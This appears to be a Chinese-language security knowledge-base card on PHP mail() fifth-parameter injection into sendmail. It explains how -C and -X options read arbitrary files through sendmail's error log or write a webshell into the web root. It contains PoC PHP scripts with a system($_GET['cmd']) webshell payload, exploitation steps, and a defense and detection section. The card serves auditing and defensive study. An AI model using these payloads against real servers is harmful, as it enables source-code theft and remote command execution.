---
id: web-php-rce-mail-fifth-param-sendmail-c-config-x-log-file-read
title: PHP mail() 第五参数未过滤透传 sendmail 选项实现任意文件读取：-C 把目标文件当配置文件加载，-X 把 unknown configuration line 解析报错连同文件行内容写入日志，读日志即得源码；同注入 -X 写 web 目录即 webshell
type: scenario
domain: web
path: web/php/rce
technique: mail-fifth-param-sendmail-c-config-x-log-arbitrary-file-read
tags:
- php
- mail
- sendmail
- argument-injection
- arbitrary-file-read
- config-file
- log-file
- webshell
- audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1422
  verified_at: '2026-12-20T11:46:30+08:00'
  notes: 已对照原文及全部5张图片核对：mail() 第五参数直传 /tmp 测试代码、-OQueueDirectory/-C/-X 选项说明、1.txt 中 unknown configuration line 逐行回显(37623 >>> ... line 1/2/4 + No local mailer defined)、-X 写 rce.php 变体、WordPress mailPassthru/mailSend/setFrom 审计链均与原文一致；未本机复跑
url: /docs/web/php/rce/web-php-rce-mail-fifth-param-sendmail-c-config-x-log-file-read/
draft: false
kb_aliases:
- mail() 第五参数任意文件读取
- sendmail -C 任意文件读取
- sendmail -X 日志读文件
- mail additional_parameters -C -X
- php mail 函数任意文件读写
- sendmail unknown configuration line 读文件
---

## 一句话结论

PHP 应用若把用户可控字符串原样作为 `mail()` 的第五个参数（`$parameters`，sendmail 额外参数）传出，攻击者可用 `-C<目标文件>` 让 sendmail 把任意可读文件当配置文件加载、`-X<日志文件>` 指定日志输出，再把日志读回：sendmail 逐行解析目标文件并把无法识别的行以 `unknown configuration line "<行内容>"` 写进日志，目标文件内容（如 PHP 源码）就出现在日志里——任意文件读取；同一注入点把 `-X` 指向 web 目录并把 PHP 代码放进邮件内容（subject/正文）即可直接写 webshell。

## 原理

- **注入面**：`mail($to, $subject, $message, $headers, $parameters)` 的第五个参数按规定是“sendmail 程序的额外参数”，PHP 把它拼到 sendmail 命令行；原文指出传给 sendmail 时没有任何过滤，参数内容直接生效（PHP 内部仅 escapeshellcmd 级处理，不禁止空格分隔的选项，见关联卡）。
- **sendmail 相关选项**（原文引官方说明）：
  - `-O option=value`：设置缺省值；其中 `QueueDirectory=queuedir` 指定邮件队列目录；
  - `-X logfile`：把进出 mailer 的全部流量（日志）写入指定文件，不限制写入目录与日志格式，会很快记录大量数据；
  - `-C file`：使用替代配置文件；官方说明指定替代配置文件时 sendmail 放弃任何 set-user-ID/set-group-ID 增强特权（即按调用用户权限读该文件）。
- **任意文件读取链**：`-OQueueDirectory=/tmp`（给出可写队列目录，让 sendmail 正常工作）+ `-C/var/www/html/phpinfo.php`（把目标文件当配置文件加载）+ `-X/var/www/html/1.txt`（把日志写进可读回的目录）。sendmail 解析 phpinfo.php 时把它当成配置语法逐行检查，`<?php`、`phpinfo();`、`?>` 之类未知行都会报 `unknown configuration line "<该行原文>"`，报错输出随日志写入 1.txt；攻击者访问 1.txt 即逐行读到目标文件源码（原文截图：1.txt 中出现 line 1/2/4 的 unknown configuration line，第 3 行是空行没有输出，最后一行 `No local mailer defined`）。
- **任意文件写入链**（同参数注入的另一种用法）：`-OQueueDirectory=/tmp -X/var/www/html/rce.php`，sendmail 的日志文件直接落到 web 目录；把含 `<?php ... ?>` 的内容放进会被写进日志的邮件 subject/正文，访问 rce.php 即执行。
- **为什么成立**：`-C`、`-X`、`-OQueueDirectory` 都是 sendmail 的合法选项，不依赖 shell 元字符；攻击者同时控制“拼入命令行的参数”（第五参数）和“日志里出现的内容”（邮件内容），读写两个方向都由 sendmail 的日志机制完成。

## 触发条件

- PHP 应用调用 `mail()`（或其封装，如 PHPMailer 的 mail 分支）且第五个参数直接或间接来自用户输入、未经白名单过滤（原文测试代码即 `$options` 直接可控）。
- 系统使用 sendmail 兼容 MTA；队列目录可写（如 /tmp）；`mail()` 未被 `disable_functions` 禁用。
- 读取：目标文件对 sendmail 运行用户（通常 web 用户）可读；`-X` 日志目录可写且攻击者能读回（web 目录最方便，也可 /tmp 再配合 LFI）。
- 写入：web 目录可写；日志文件能被 web 访问解析。

## 利用步骤

1. 确认 `mail()` 第五参数可控（参数直接进入 `$options` 或发件人拼接串）。
2. 任意文件读取：传 `-OQueueDirectory=/tmp -C<目标文件> -X<web 可访问日志路径>` 触发 `mail()`。
3. 访问日志文件：得到形如 `<pid> >>> <目标文件>: line N: unknown configuration line "<该行内容>"` 的输出，逐行还原目标文件（如源码、配置）。
4. 任意文件写入：改 `-X<web 目录/rce.php>`，把 `<?php ... ?>` 放到邮件 subject/正文/发件人名等会进日志的位置，访问 rce.php 得 webshell。

## PoC

原文任意文件读取测试代码：

```php
<?php
$to = 'a@b.c';
$subject = '<?php system($_GET["cmd"]); ?>';
$message = '';
$headers = '';
$options = '-OQueueDirectory=/tmp -C/var/www/html/phpinfo.php -X/var/www/html/1.txt';
mail($to, $subject, $message, $headers, $options);
?>
```

原文任意文件写入测试代码：

```php
<?php
$to = 'a@b.c';
$subject = '<?php system($_GET["cmd"]); ?>';
$message = '';
$headers = '';
$options = '-OQueueDirectory=/tmp -X/var/www/html/rce.php';
mail($to, $subject, $message, $headers, $options);
?>
```

读取后在 1.txt 中看到的内容（原文截图）：

```text
37623 >>> /var/www/html/phpinfo.php: line 1: unknown configuration line "<?php"
37623 >>> /var/www/html/phpinfo.php: line 2: unknown configuration line "phpinfo();"
37623 >>> /var/www/html/phpinfo.php: line 4: unknown configuration line "?>"
37623 >>> No local mailer defined
```

说明：以上为原文测试代码与截图内容的整理，未在本机复跑。

## 变体与关联

- 同 sink 的已有卡（mail() 第五参数注入 + 过滤绕过后 -X 写日志 webshell）：[[web-php-rce-mail-additional-parameters-sendmail-x-log-webshell]]。
- 框架/组件路径：[[web-php-rce-phpmailer-cve-2016-10033-sender-email-sendmail-queuedirectory-x-log-webshell]]（PHPMailer < 5.2.18 的 `-f` 拼接 → `-OQueueDirectory/-X`）、[[web-php-rce-phpmailer-exim-be-expansion-command-exec]]（exim `-be` 变体）。
- 原文第 3 节给出 WordPress < 4.7.1（CVE-2016-10033）的源码审计线索：`mailPassthru` 第五参数 ← `mailSend` 的 `$params = sprintf('-f%s', $this->Sender)` ← `setFrom()` 的 `$this->Sender = $address` ← `pluggable.php` 的 `$from_email = 'wordpress@' . $sitename` ← `$_SERVER['SERVER_NAME']`（Host 头可控）；原文说明真正利用还需绕过过滤，未在本文展开。
- 变体：`-X` 指向 /tmp 等不可直接访问目录 + 文件包含（LFI）读回；`-C` 也可加载其它配置文件观察解析差异（合法配置项会被消费而不回显）。
- 边界：目标文件行若恰为合法 sendmail 配置项会被解析而不进报错；目标文件需 web 用户可读（sendmail 用 `-C` 时放弃 setuid 特权，读不了仅 root 可读的文件）；非 sendmail MTA（postfix/exim）不支持这套选项。

## 检测与防御

- **代码层**：禁止把用户输入拼进 `mail()` 第五参数；必须传 `-f` 时对发件地址做严格白名单 + 转义；用 SMTP 库替代 `mail()`；`disable_functions` 禁用 `mail()`；审计时全局搜索 `mail(` 的第五参数（原文演示用法师/Seay 源码审计工具搜 `mail`、`mailPassthru`、`mailSend`、`setFrom` 逐层回溯）。
- **系统层**：sendmail 进程最小权限；web 目录不可写；限制 sendmail 可写路径；WAF 对请求中出现 `-C`、`-X`、`-OQueueDirectory`、`sendmail` 选项串告警。
- **检测**：web 目录出现含 `>>>` + `unknown configuration line` 等 sendmail 日志特征的新文件；进程树/审计日志中 web 用户执行 `sendmail -C ... -X ...`；邮件日志异常写入。
